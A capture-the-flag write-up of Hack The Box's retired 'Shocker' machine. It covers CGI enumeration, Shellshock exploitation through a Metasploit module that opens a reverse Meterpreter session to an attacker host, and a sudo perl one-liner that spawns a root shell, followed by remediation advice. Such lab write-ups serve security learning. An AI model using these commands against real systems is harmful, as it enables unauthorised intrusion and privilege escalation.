# HackTheBox — Shocker

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Target IP:** 10.10.10.56 *(HTB-assigned, changes per instance)*
**Skills:** CGI directory enumeration, Shellshock (CVE-2014-6271) exploitation via Metasploit, sudo misconfiguration abuse (`perl`)

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values have been redacted below — only the method is shown.

## Summary

Shocker is a beginner-friendly Linux machine that gets its name from the vulnerability it demonstrates: **Shellshock** (CVE-2014-6271), a critical remote code execution flaw in Bash's handling of environment variables, reachable here through a CGI script. Exploiting it with a Metasploit module provides an immediate shell as `shelly`. Root is obtained through a trivially exploitable sudo rule permitting `perl`.

## Enumeration

### Nmap

```
80/tcp   open  http    Apache httpd 2.4.18 (Ubuntu)
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
```

Note the non-standard SSH port (2222) alongside the standard HTTP port.

### Directory Enumeration (Gobuster)

An initial Gobuster scan against the web root returned mostly `403 Forbidden` responses, but flagged `/cgi-bin/` as present (also forbidden when browsed directly):

```
/cgi-bin/             (Status: 403)
/index.html           (Status: 200)
```

Running Gobuster again, this time scoped inside `/cgi-bin/`, revealed an accessible script:

```
/user.sh              (Status: 200)
```

A web server serving executable shell scripts out of a `cgi-bin` directory is a strong indicator the host may be vulnerable to **Shellshock**.

## Initial Access

### CVE-2014-6271 — Shellshock

Shellshock is a vulnerability in GNU Bash where specially crafted environment variables containing trailing shell commands after a function definition are executed by Bash upon shell invocation. On a system using Bash to process CGI requests (a common configuration where the web server passes HTTP headers into the CGI script's environment), this allows an attacker to execute arbitrary commands simply by injecting a malicious payload into an HTTP header processed by the vulnerable `user.sh` script.

### Exploitation via Metasploit

A Metasploit module exists for exploiting Shellshock against vulnerable CGI scripts:

```
msfconsole
search shellshock
use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS 10.10.10.56
set TARGETURI /cgi-bin/user.sh
set LHOST <attacker-ip>
run
```

This returned a Meterpreter session. Upgrading to a standard interactive shell:

```
shell
bash -i
```

Confirmed the session was running as the user **`shelly`**. `user.txt` was retrieved from `/home/shelly`.

## Privilege Escalation

Running `sudo -l` as `shelly` revealed permission to run `perl` as root:

```
(ALL) NOPASSWD: /usr/bin/perl
```

[GTFOBins](https://gtfobins.github.io/gtfobins/perl/#sudo) documents that `perl` can be used to break out to a fully privileged shell when run with elevated rights via sudo, since it can directly `exec` an arbitrary program:

```bash
sudo perl -e 'exec "/bin/bash";'
```

This spawned a shell running as **root**. `root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2014-6271 (Shellshock) | Outdated Bash version vulnerable to environment-variable function injection, reachable via a CGI script | Patch Bash to a version with the Shellshock fix; avoid invoking Bash to process untrusted CGI/HTTP input entirely where possible |
| Unauthenticated CGI script exposure | A shell script in `cgi-bin` was reachable and executable with no authentication | Restrict or remove unnecessary CGI scripts; apply least-privilege web server configuration |
| Unsafe sudo rule on `perl` | `perl` is not sudo-safe — it can directly execute arbitrary programs via its `exec`/`system` functions | Never grant sudo access to general-purpose scripting language interpreters; if a specific script must run with elevated rights, scope the sudo rule to that exact script only |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory/CGI enumeration
- Metasploit (`exploit/multi/http/apache_mod_cgi_bash_env_exec`) — Shellshock exploitation
- `perl` — privilege escalation via sudo misconfiguration (per GTFOBins)
